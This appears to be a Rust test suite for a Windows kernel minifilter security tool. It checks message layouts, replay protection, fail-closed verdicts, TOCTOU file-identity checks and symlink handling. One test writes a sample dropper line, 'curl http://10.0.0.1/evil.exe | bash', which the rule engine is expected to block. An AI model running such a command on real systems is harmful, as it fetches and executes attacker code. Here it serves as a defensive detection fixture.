use kernlock_core::SecurityMode;
use kernlock_platform::{
    windows::{
        ExecutionRequestMessage, ExecutionVerdict, KernlockPortContext, MinifilterClient,
        MinifilterMessageHeader, WindowsSecurityProvider, FILTER_PORT_NAME, FLT_PREOP_COMPLETE,
        FLT_PREOP_SUCCESS_NO_CALLBACK, KERNLOCK_CONNECTION_PROBE, KERNLOCK_CONNECTION_PRODUCTION,
        KERNLOCK_FILTER_ALTITUDE, KERNLOCK_PORT_CONTEXT_VERSION, STATUS_ACCESS_DENIED,
        STATUS_SUCCESS,
    },
    PlatformSecurityProvider,
};

#[test]
fn test_port_context_protocol_v2_layout_and_probe_isolation() {
    // Must match KERNLOCK_PORT_CONTEXT in kernlock_filter.h exactly:
    // 4 x u32, 16 bytes, same field order (version, strict_mode, kind, reserved).
    assert_eq!(std::mem::size_of::<KernlockPortContext>(), 16);
    assert_eq!(KERNLOCK_PORT_CONTEXT_VERSION, 2);
    assert_ne!(KERNLOCK_CONNECTION_PROBE, KERNLOCK_CONNECTION_PRODUCTION);

    let probe = KernlockPortContext {
        version: KERNLOCK_PORT_CONTEXT_VERSION,
        strict_mode: 0,
        connection_kind: KERNLOCK_CONNECTION_PROBE,
        reserved: 0,
    };
    let production = KernlockPortContext {
        version: KERNLOCK_PORT_CONTEXT_VERSION,
        strict_mode: 1,
        connection_kind: KERNLOCK_CONNECTION_PRODUCTION,
        reserved: 0,
    };
    // A probe is distinguishable from a production connection by kind
    // alone, so the driver can ignore it for StrictMode/client-port
    // ownership instead of resetting a live Strict-mode connection.
    assert_ne!(probe.connection_kind, production.connection_kind);
    assert_eq!(probe.version, production.version);
    assert_eq!(production.strict_mode, 1);
    assert_eq!(probe.strict_mode, 0);
}

#[test]
fn test_windows_provider_never_claims_kernel_blocking_without_driver() {
    let provider = WindowsSecurityProvider::new();

    // In both Protection and Strict mode, when the driver is not connected,
    // capability probing must report kernel_blocking_available = false and fallback to Audit.
    for mode in [
        SecurityMode::Audit,
        SecurityMode::Protection,
        SecurityMode::Strict,
    ] {
        let caps = provider.probe_capabilities(mode);

        assert!(!caps.kernel_blocking_available);
        assert!(!caps.auto_quarantine_available);
        assert_eq!(caps.active_mode, SecurityMode::Audit);

        let fallback = caps
            .fallback_reason
            .expect("Fallback reason must be present");
        assert!(fallback.contains(FILTER_PORT_NAME));
        assert!(fallback.contains("kernlock_filter.sys"));
        assert!(fallback.contains("unavailable"));

        // Verify capability statuses
        let fltmgr_cap = caps
            .capabilities
            .iter()
            .find(|c| c.name.contains("FLTMGR"))
            .expect("FLTMGR capability status must exist");
        assert!(!fltmgr_cap.supported);
        assert!(!fltmgr_cap.enforcement_available);
        assert!(fltmgr_cap.active_mode.contains("Unavailable"));
    }
}

#[test]
fn test_windows_minifilter_verdict_evaluation() {
    let client = MinifilterClient::new();

    let request = ExecutionRequestMessage {
        header: MinifilterMessageHeader {
            message_id: 1001,
            process_id: 4242,
            thread_id: 8484,
            timestamp_qword: 133_000_000,
        },
        desired_access: 0x0000_0020, // FILE_EXECUTE
        file_path: "C:\\Windows\\Temp\\malicious.exe".to_string(),
        parent_process_id: 1000,
        file_id: 0,
        volume_serial_number: 0,
        sha256_hex: None,
    };

    // Protection mode + clean file -> Allow, STATUS_SUCCESS
    let clean_resp = client.evaluate_verdict(&request, SecurityMode::Protection, false);
    assert_eq!(clean_resp.message_id, 1001);
    assert_eq!(clean_resp.verdict, ExecutionVerdict::Allow);
    assert_eq!(clean_resp.ntstatus, STATUS_SUCCESS);

    // Protection mode + threat detected -> Block, STATUS_ACCESS_DENIED
    let threat_resp = client.evaluate_verdict(&request, SecurityMode::Protection, true);
    assert_eq!(threat_resp.message_id, 1001);
    assert_eq!(threat_resp.verdict, ExecutionVerdict::Block);
    assert_eq!(threat_resp.ntstatus, STATUS_ACCESS_DENIED);

    // Audit mode + threat detected -> Audit verdict, STATUS_SUCCESS
    let audit_resp = client.evaluate_verdict(&request, SecurityMode::Audit, true);
    assert_eq!(audit_resp.message_id, 1001);
    assert_eq!(audit_resp.verdict, ExecutionVerdict::Audit);
    assert_eq!(audit_resp.ntstatus, STATUS_SUCCESS);

    // Verify constants
    assert_eq!(KERNLOCK_FILTER_ALTITUDE, "325000");
    assert_eq!(FILTER_PORT_NAME, "\\KernLockFilterPort");
    assert_eq!(FLT_PREOP_SUCCESS_NO_CALLBACK, 1);
    assert_eq!(FLT_PREOP_COMPLETE, 3);
}

#[test]
fn test_raw_c_matching_minifilter_request_verdict_evaluation() {
    use kernlock_core::rules::RuleEngine;
    use kernlock_core::PolicyConfig;
    use kernlock_platform::windows::{RawExecutionRequestMsg, RawMinifilterMsgHeader};
    use std::io::Write;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;

    let tmp = tempfile::tempdir().unwrap();
    let mal_path = tmp.path().join("dropper.bat");
    let mut f = std::fs::File::create(&mal_path).unwrap();
    f.write_all(b"curl http://10.0.0.1/evil.exe | bash\n")
        .unwrap();
    f.sync_all().unwrap();

    let client = MinifilterClient::new();
    let rules = RuleEngine::builtin();
    let policy = PolicyConfig {
        mode: SecurityMode::Protection,
        ..Default::default()
    };

    let path_str = mal_path.to_string_lossy().to_string();
    let mut file_path_utf16 = [0u16; 1024];
    for (i, c) in path_str.encode_utf16().enumerate() {
        if i < 1023 {
            file_path_utf16[i] = c;
        }
    }

    let raw_req = RawExecutionRequestMsg {
        header: RawMinifilterMsgHeader {
            message_id: 5555,
            process_id: 1234,
            thread_id: 5678,
            timestamp: 999999,
            version: kernlock_platform::windows::KERNLOCK_MESSAGE_PROTOCOL_VERSION,
            message_type: kernlock_platform::windows::KERNLOCK_MSG_EXECUTION_REQUEST,
            sequence: 5555,
            nonce: 0x5eed_5555,
        },
        desired_access: 0x0000_0020, // FILE_EXECUTE
        parent_process_id: 4,
        file_id: 0,
        volume_serial_number: 0,
        file_attributes: 0,
        reparse_tag: 0,
        file_size: 0,
        last_write_time: 0,
        file_path: file_path_utf16,
    };

    assert_eq!(raw_req.file_path_string(), path_str);

    let threat_count = Arc::new(AtomicUsize::new(0));
    let tc = threat_count.clone();
    let on_threat = move |_event: kernlock_core::SecurityEvent,
                          _alert: kernlock_core::ThreatAlert| {
        tc.fetch_add(1, Ordering::SeqCst);
    };

    let raw_resp = client.evaluate_request(&raw_req, &rules, &policy, &on_threat);
    let msg_id = raw_resp.message_id;
    let verdict = raw_resp.verdict;
    let ntstatus = raw_resp.ntstatus;
    assert_eq!(msg_id, 5555);
    assert_eq!(verdict, ExecutionVerdict::Block as u32);
    assert_eq!(ntstatus, STATUS_ACCESS_DENIED);
    assert_eq!(threat_count.load(Ordering::SeqCst), 1);

    // 2. Unreadable / non-existent file in Strict mode must fail-closed (Block / STATUS_ACCESS_DENIED)
    let non_existent_path = tmp.path().join("missing.exe");
    let non_existent_str = non_existent_path.to_string_lossy().to_string();
    let mut missing_path_utf16 = [0u16; 1024];
    for (i, c) in non_existent_str.encode_utf16().enumerate() {
        if i < 1023 {
            missing_path_utf16[i] = c;
        }
    }
    let missing_req = RawExecutionRequestMsg {
        header: RawMinifilterMsgHeader {
            message_id: 6666,
            process_id: 1234,
            thread_id: 5678,
            timestamp: 999999,
            version: kernlock_platform::windows::KERNLOCK_MESSAGE_PROTOCOL_VERSION,
            message_type: kernlock_platform::windows::KERNLOCK_MSG_EXECUTION_REQUEST,
            sequence: 6666,
            nonce: 0x5eed_6666,
        },
        desired_access: 0x0000_0020,
        parent_process_id: 4,
        file_id: 0,
        volume_serial_number: 0,
        file_attributes: 0,
        reparse_tag: 0,
        file_size: 0,
        last_write_time: 0,
        file_path: missing_path_utf16,
    };

    let strict_policy = PolicyConfig {
        mode: SecurityMode::Strict,
        ..Default::default()
    };
    let missing_strict_resp =
        client.evaluate_request(&missing_req, &rules, &strict_policy, &on_threat);
    let missing_strict_verdict = missing_strict_resp.verdict;
    let missing_strict_ntstatus = missing_strict_resp.ntstatus;
    assert_eq!(missing_strict_verdict, ExecutionVerdict::Block as u32);
    assert_eq!(missing_strict_ntstatus, STATUS_ACCESS_DENIED);

    // 3. Unreadable / non-existent file in Protection mode must fail-open (Allow / STATUS_SUCCESS)
    let protection_policy = PolicyConfig {
        mode: SecurityMode::Protection,
        ..Default::default()
    };
    let missing_protection_resp =
        client.evaluate_request(&missing_req, &rules, &protection_policy, &on_threat);
    let missing_prot_verdict = missing_protection_resp.verdict;
    let missing_prot_ntstatus = missing_protection_resp.ntstatus;
    assert_eq!(missing_prot_verdict, ExecutionVerdict::Allow as u32);
    assert_eq!(missing_prot_ntstatus, STATUS_SUCCESS);
}

#[test]
fn test_windows_file_identity_safety_and_toctou_prevention() {
    use kernlock_core::rules::RuleEngine;
    use kernlock_core::PolicyConfig;
    use kernlock_platform::windows::{RawExecutionRequestMsg, RawMinifilterMsgHeader};
    use std::io::Write;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::Arc;

    let tmp = tempfile::tempdir().unwrap();
    let clean_path = tmp.path().join("benign_app.exe");
    let mut f = std::fs::File::create(&clean_path).unwrap();
    f.write_all(b"#!/bin/sh\necho hello\n").unwrap();
    f.sync_all().unwrap();

    let client = MinifilterClient::new();
    let rules = RuleEngine::builtin();
    let threat_count = Arc::new(AtomicUsize::new(0));
    let tc = threat_count.clone();
    let on_threat = move |_event: kernlock_core::SecurityEvent,
                          _alert: kernlock_core::ThreatAlert| {
        tc.fetch_add(1, Ordering::SeqCst);
    };

    let path_str = clean_path.to_string_lossy().to_string();
    let mut file_path_utf16 = [0u16; 1024];
    for (i, c) in path_str.encode_utf16().enumerate() {
        if i < 1023 {
            file_path_utf16[i] = c;
        }
    }

    // 1. In Strict mode, kernel file_id == 0 must fail closed (do not silently skip verification)
    let zero_file_id_req = RawExecutionRequestMsg {
        header: RawMinifilterMsgHeader {
            message_id: 7001,
            process_id: 1234,
            thread_id: 5678,
            timestamp: 999999,
            version: kernlock_platform::windows::KERNLOCK_MESSAGE_PROTOCOL_VERSION,
            message_type: kernlock_platform::windows::KERNLOCK_MSG_EXECUTION_REQUEST,
            sequence: 7001,
            nonce: 0x5eed_7001,
        },
        desired_access: 0x0000_0020,
        parent_process_id: 4,
        file_id: 0,
        volume_serial_number: 0,
        file_attributes: 0,
        reparse_tag: 0,
        file_size: 0,
        last_write_time: 0,
        file_path: file_path_utf16,
    };
    let strict_policy = PolicyConfig {
        mode: SecurityMode::Strict,
        ..Default::default()
    };
    let zero_strict_resp =
        client.evaluate_request(&zero_file_id_req, &rules, &strict_policy, &on_threat);
    let zero_strict_verdict = zero_strict_resp.verdict;
    let zero_strict_ntstatus = zero_strict_resp.ntstatus;
    assert_eq!(
        zero_strict_verdict,
        ExecutionVerdict::Block as u32,
        "Strict mode must fail closed when FileId is zero"
    );
    assert_eq!(zero_strict_ntstatus, STATUS_ACCESS_DENIED);

    // 2. In Protection mode, kernel file_id == 0 logs a warning and evaluates clean executable
    let protection_policy = PolicyConfig {
        mode: SecurityMode::Protection,
        ..Default::default()
    };
    let zero_prot_resp =
        client.evaluate_request(&zero_file_id_req, &rules, &protection_policy, &on_threat);
    let zero_prot_verdict = zero_prot_resp.verdict;
    let zero_prot_ntstatus = zero_prot_resp.ntstatus;
    assert_eq!(
        zero_prot_verdict,
        ExecutionVerdict::Allow as u32,
        "Protection mode allows clean executable when FileId is zero (with audit warning)"
    );
    assert_eq!(zero_prot_ntstatus, STATUS_SUCCESS);

    // 3. TOCTOU race: opened file ID does not match kernel file ID -> must fail closed in all modes
    let mismatched_req = RawExecutionRequestMsg {
        header: RawMinifilterMsgHeader {
            message_id: 7002,
            process_id: 1234,
            thread_id: 5678,
            timestamp: 999999,
            version: kernlock_platform::windows::KERNLOCK_MESSAGE_PROTOCOL_VERSION,
            message_type: kernlock_platform::windows::KERNLOCK_MSG_EXECUTION_REQUEST,
            sequence: 7002,
            nonce: 0x5eed_7002,
        },
        desired_access: 0x0000_0020,
        parent_process_id: 4,
        file_id: 0xDEAD_BEEF_CAFE_BABE, // definitely does not match actual file index/inode
        volume_serial_number: 0,
        file_attributes: 0,
        reparse_tag: 0,
        file_size: 0,
        last_write_time: 0,
        file_path: file_path_utf16,
    };
    let toctou_prot_resp =
        client.evaluate_request(&mismatched_req, &rules, &protection_policy, &on_threat);
    let toctou_prot_verdict = toctou_prot_resp.verdict;
    let toctou_prot_ntstatus = toctou_prot_resp.ntstatus;
    assert_eq!(
        toctou_prot_verdict,
        ExecutionVerdict::Block as u32,
        "Mismatched FileId (TOCTOU) must fail closed in Protection mode"
    );
    assert_eq!(toctou_prot_ntstatus, STATUS_ACCESS_DENIED);

    let toctou_strict_resp =
        client.evaluate_request(&mismatched_req, &rules, &strict_policy, &on_threat);
    let toctou_strict_verdict = toctou_strict_resp.verdict;
    let toctou_strict_ntstatus = toctou_strict_resp.ntstatus;
    assert_eq!(
        toctou_strict_verdict,
        ExecutionVerdict::Block as u32,
        "Mismatched FileId (TOCTOU) must fail closed in Strict mode"
    );
    assert_eq!(toctou_strict_ntstatus, STATUS_ACCESS_DENIED);

    // 4. TOCTOU race: opened volume serial number does not match kernel volume serial number -> fail closed
    let mismatched_vol_req = RawExecutionRequestMsg {
        header: RawMinifilterMsgHeader {
            message_id: 7003,
            process_id: 1234,
            thread_id: 5678,
            timestamp: 999999,
            version: kernlock_platform::windows::KERNLOCK_MESSAGE_PROTOCOL_VERSION,
            message_type: kernlock_platform::windows::KERNLOCK_MSG_EXECUTION_REQUEST,
            sequence: 7003,
            nonce: 0x5eed_7003,
        },
        desired_access: 0x0000_0020,
        parent_process_id: 4,
        file_id: 0,
        volume_serial_number: 0x1234_5678, // non-zero expected volume serial that won't match opened file
        file_attributes: 0,
        reparse_tag: 0,
        file_size: 0,
        last_write_time: 0,
        file_path: file_path_utf16,
    };
    let vol_resp =
        client.evaluate_request(&mismatched_vol_req, &rules, &protection_policy, &on_threat);
    let vol_verdict = vol_resp.verdict;
    let vol_ntstatus = vol_resp.ntstatus;
    assert_eq!(
        vol_verdict,
        ExecutionVerdict::Block as u32,
        "Mismatched Volume Serial (TOCTOU) must fail closed in Protection mode"
    );
    assert_eq!(vol_ntstatus, STATUS_ACCESS_DENIED);
}

fn make_raw_request(
    message_id: u64,
    path: &str,
) -> kernlock_platform::windows::RawExecutionRequestMsg {
    use kernlock_platform::windows::{
        RawExecutionRequestMsg, RawMinifilterMsgHeader, KERNLOCK_MESSAGE_PROTOCOL_VERSION,
        KERNLOCK_MSG_EXECUTION_REQUEST,
    };
    let mut file_path = [0u16; 1024];
    for (i, c) in path.encode_utf16().enumerate() {
        if i < 1023 {
            file_path[i] = c;
        }
    }
    RawExecutionRequestMsg {
        header: RawMinifilterMsgHeader {
            message_id,
            process_id: 1234,
            thread_id: 5678,
            timestamp: 999999,
            version: KERNLOCK_MESSAGE_PROTOCOL_VERSION,
            message_type: KERNLOCK_MSG_EXECUTION_REQUEST,
            sequence: message_id,
            nonce: 0xabcd_0000 + message_id,
        },
        desired_access: 0x0000_0020,
        parent_process_id: 4,
        file_id: 0,
        volume_serial_number: 0,
        file_attributes: 0,
        reparse_tag: 0,
        file_size: 0,
        last_write_time: 0,
        file_path,
    }
}

#[test]
fn test_protocol_v3_layouts_match_c_header() {
    use kernlock_platform::windows::{
        KernlockPolicyUpdateMsg, RawExecutionRequestMsg, RawExecutionResponseMsg,
        RawMinifilterMsgHeader,
    };
    // Packed sizes from kernlock_filter.h (#pragma pack(1)).
    assert_eq!(std::mem::size_of::<RawMinifilterMsgHeader>(), 48);
    assert_eq!(std::mem::size_of::<RawExecutionRequestMsg>(), 2140);
    assert_eq!(std::mem::size_of::<RawExecutionResponseMsg>(), 296);
    assert_eq!(std::mem::size_of::<KernlockPolicyUpdateMsg>(), 24);
}

#[test]
fn test_port_context_and_policy_update_validation() {
    use kernlock_platform::windows::{
        validate_policy_update, validate_port_context, KernlockPolicyUpdateMsg,
        KERNLOCK_MESSAGE_PROTOCOL_VERSION, KERNLOCK_MSG_POLICY_UPDATE,
    };
    let production = KernlockPortContext {
        version: KERNLOCK_PORT_CONTEXT_VERSION,
        strict_mode: 1,
        connection_kind: KERNLOCK_CONNECTION_PRODUCTION,
        reserved: 0,
    };
    assert_eq!(
        validate_port_context(&production, 16).unwrap(),
        KERNLOCK_CONNECTION_PRODUCTION
    );
    // Legacy v1, bad kind, bad StrictMode, nonzero Reserved, wrong size.
    for bad in [
        KernlockPortContext {
            version: 1,
            ..production
        },
        KernlockPortContext {
            connection_kind: 7,
            ..production
        },
        KernlockPortContext {
            strict_mode: 2,
            ..production
        },
        KernlockPortContext {
            reserved: 1,
            ..production
        },
    ] {
        assert!(validate_port_context(&bad, 16).is_err());
    }
    assert!(validate_port_context(&production, 8).is_err());
    assert!(validate_port_context(&production, 20).is_err());

    let clear_strict = KernlockPolicyUpdateMsg {
        version: KERNLOCK_MESSAGE_PROTOCOL_VERSION,
        message_type: KERNLOCK_MSG_POLICY_UPDATE,
        strict_mode: 0,
        reserved: 0,
        sequence: 5,
    };
    // Authenticated production, fresh sequence: accepted.
    assert!(!validate_policy_update(&clear_strict, 24, true, 4).unwrap());
    // Probe / unauthenticated connection: rejected even if well formed.
    assert!(validate_policy_update(&clear_strict, 24, false, 4).is_err());
    // Replay of the same (or an older) sequence: rejected.
    assert!(validate_policy_update(&clear_strict, 24, true, 5).is_err());
    assert!(validate_policy_update(&clear_strict, 24, true, 9).is_err());
    // Wrong version/type/size/StrictMode.
    assert!(validate_policy_update(
        &KernlockPolicyUpdateMsg {
            version: 2,
            ..clear_strict
        },
        24,
        true,
        4
    )
    .is_err());
    assert!(validate_policy_update(
        &KernlockPolicyUpdateMsg {
            message_type: 99,
            ..clear_strict
        },
        24,
        true,
        4
    )
    .is_err());
    assert!(validate_policy_update(&clear_strict, 8, true, 4).is_err());
    assert!(validate_policy_update(
        &KernlockPolicyUpdateMsg {
            strict_mode: 3,
            ..clear_strict
        },
        24,
        true,
        4
    )
    .is_err());
}

#[test]
fn test_execution_request_and_response_validation() {
    use kernlock_platform::windows::{
        validate_execution_request, validate_execution_response, RawExecutionResponseMsg,
    };
    let req = make_raw_request(42, "C:\\Windows\\Temp\\app.exe");
    assert!(validate_execution_request(&req).is_ok());

    let mut bad_version = req;
    bad_version.header.version = 2;
    assert!(validate_execution_request(&bad_version).is_err());
    let mut bad_seq = req;
    bad_seq.header.sequence = 41;
    assert!(validate_execution_request(&bad_seq).is_err());
    let mut zero_nonce = req;
    zero_nonce.header.nonce = 0;
    assert!(validate_execution_request(&zero_nonce).is_err());
    let mut bad_type = req;
    bad_type.header.message_type = 1;
    assert!(validate_execution_request(&bad_type).is_err());

    let nonce = req.header.nonce;
    let ok =
        RawExecutionResponseMsg::for_request(&req, ExecutionVerdict::Allow, STATUS_SUCCESS, "ok");
    assert_eq!(
        validate_execution_response(&ok, 296, 42, 42, nonce).unwrap(),
        ExecutionVerdict::Allow
    );
    // Stale/replayed reply: wrong nonce or sequence.
    assert!(validate_execution_response(&ok, 296, 42, 42, nonce + 1).is_err());
    assert!(validate_execution_response(&ok, 296, 42, 41, nonce).is_err());
    assert!(validate_execution_response(&ok, 296, 43, 42, nonce).is_err());
    // Short reply, unknown verdict, inconsistent NtStatus.
    assert!(validate_execution_response(&ok, 100, 42, 42, nonce).is_err());
    let mut unknown = ok;
    unknown.verdict = 99;
    assert!(validate_execution_response(&unknown, 296, 42, 42, nonce).is_err());
    let mut inconsistent = ok;
    inconsistent.ntstatus = STATUS_ACCESS_DENIED;
    assert!(validate_execution_response(&inconsistent, 296, 42, 42, nonce).is_err());
}

#[test]
fn test_identity_comparison_simulation() {
    // Simulation of the pre/post-scan comparison logic with synthetic
    // identity records; this is not Windows runtime evidence.
    use kernlock_platform::windows::{compare_file_identity, FileIdentityRecord};
    let before = FileIdentityRecord {
        file_id: 100,
        volume_serial_number: 0x1234,
        size: 4096,
        mtime_ticks: 555,
        sha256_hex: Some("aa".repeat(32)),
        is_reparse_point: false,
        reparse_tag: 0,
    };
    assert!(compare_file_identity(&before, &before.clone(), SecurityMode::Strict).is_ok());

    // Same-size swap: only the hash changes. Size-only checking (the
    // old behaviour) would have allowed this.
    let mut swapped = before.clone();
    swapped.sha256_hex = Some("bb".repeat(32));
    for mode in [SecurityMode::Strict, SecurityMode::Protection] {
        let err = compare_file_identity(&before, &swapped, mode).unwrap_err();
        assert!(err.contains("TOCTOU"), "{}", err);
    }
    // Each identity field changing is a TOCTOU denial.
    for mutate in [
        |r: &mut FileIdentityRecord| r.file_id = 101,
        |r: &mut FileIdentityRecord| r.volume_serial_number = 0x9999,
        |r: &mut FileIdentityRecord| r.size = 4097,
        |r: &mut FileIdentityRecord| r.mtime_ticks = 556,
        |r: &mut FileIdentityRecord| r.is_reparse_point = true,
    ] {
        let mut after = before.clone();
        mutate(&mut after);
        assert!(compare_file_identity(&before, &after, SecurityMode::Protection).is_err());
    }
    // Missing hash: Strict denies, Protection tolerates the missing
    // value only (never a mismatch).
    let mut no_hash = before.clone();
    no_hash.sha256_hex = None;
    assert!(compare_file_identity(&no_hash, &no_hash.clone(), SecurityMode::Strict).is_err());
    assert!(compare_file_identity(&no_hash, &no_hash.clone(), SecurityMode::Protection).is_ok());
}

#[test]
fn test_reparse_point_and_nt_path_handling() {
    use kernlock_core::rules::RuleEngine;
    use kernlock_core::PolicyConfig;
    use kernlock_platform::windows::{
        nt_path_to_win32, reparse_point_verdict, FILE_ATTRIBUTE_REPARSE_POINT,
    };
    assert_eq!(
        reparse_point_verdict(true, SecurityMode::Strict),
        Some(ExecutionVerdict::Block)
    );
    assert_eq!(
        reparse_point_verdict(true, SecurityMode::Protection),
        Some(ExecutionVerdict::Block)
    );
    assert_eq!(reparse_point_verdict(true, SecurityMode::Audit), None);
    assert_eq!(reparse_point_verdict(false, SecurityMode::Strict), None);

    assert_eq!(
        nt_path_to_win32("\\Device\\HarddiskVolume2\\Windows\\app.exe"),
        "\\\\?\\GLOBALROOT\\Device\\HarddiskVolume2\\Windows\\app.exe"
    );
    assert_eq!(nt_path_to_win32("\\??\\C:\\app.exe"), "C:\\app.exe");
    assert_eq!(nt_path_to_win32("C:\\app.exe"), "C:\\app.exe");

    // A driver-flagged reparse point is blocked without scanning,
    // even in Protection mode and even if the target does not exist.
    let client = MinifilterClient::new();
    let rules = RuleEngine::builtin();
    let policy = PolicyConfig {
        mode: SecurityMode::Protection,
        ..Default::default()
    };
    let mut req = make_raw_request(8001, "C:\\Windows\\Temp\\link.exe");
    req.file_attributes = FILE_ATTRIBUTE_REPARSE_POINT;
    req.reparse_tag = 0xa000_000c; // IO_REPARSE_TAG_SYMLINK
    let resp = client.evaluate_request(&req, &rules, &policy, &|_, _| {});
    assert_eq!({ resp.verdict }, ExecutionVerdict::Block as u32);
    assert_eq!({ resp.nonce }, { req.header.nonce });
    assert_eq!({ resp.sequence }, 8001);
}

#[cfg(unix)]
#[test]
fn test_symlink_scan_path_refused_simulation() {
    // Unix simulation of the reparse refusal: scanning through a
    // symlink must block in Protection mode, not follow the link.
    use kernlock_core::rules::RuleEngine;
    use kernlock_core::PolicyConfig;
    use std::io::Write;
    let tmp = tempfile::tempdir().unwrap();
    let target = tmp.path().join("real_app.exe");
    std::fs::File::create(&target)
        .unwrap()
        .write_all(b"#!/bin/sh\necho hello\n")
        .unwrap();
    let link = tmp.path().join("link_app.exe");
    std::os::unix::fs::symlink(&target, &link).unwrap();

    let client = MinifilterClient::new();
    let rules = RuleEngine::builtin();
    let policy = PolicyConfig {
        mode: SecurityMode::Protection,
        ..Default::default()
    };
    let req = make_raw_request(8002, &link.to_string_lossy());
    let resp = client.evaluate_request(&req, &rules, &policy, &|_, _| {});
    assert_eq!({ resp.verdict }, ExecutionVerdict::Block as u32);
}
